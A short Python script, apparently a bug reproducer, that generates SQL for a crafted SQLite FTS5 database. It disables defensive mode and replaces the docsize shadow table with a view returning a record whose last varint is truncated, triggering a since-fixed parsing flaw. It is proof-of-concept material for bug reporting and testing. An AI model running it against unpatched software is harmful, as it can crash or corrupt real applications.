#!/usr/bin/env python3
"""docsize.py - generator of the crafted FTS5 database for bug 251a6ce62e
(SQLite forum 2026-12-27, Q7 / LeoQ7_; fixed by check-in 7386ba0af6949 /
git 624cd843d5).  Verbatim from the forum post:
https://sqlite.org/bugs/info/251a6ce62e

135 FTS5 columns; the %_docsize shadow table is replaced by a view that
returns a 1208-byte record whose last varint (0x80 0x80) is truncated.
"""
cols = ','.join(f'c{i}' for i in range(135))
blob = '80' * 1207 + '80'
print(f""".dbconfig defensive off
CREATE VIRTUAL TABLE t USING fts5({cols});
INSERT INTO t(c0) VALUES('abc');
DROP TABLE t_docsize;
CREATE VIEW t_docsize AS
  SELECT id, substr(x'{blob}', id) AS sz FROM t_content;
""")
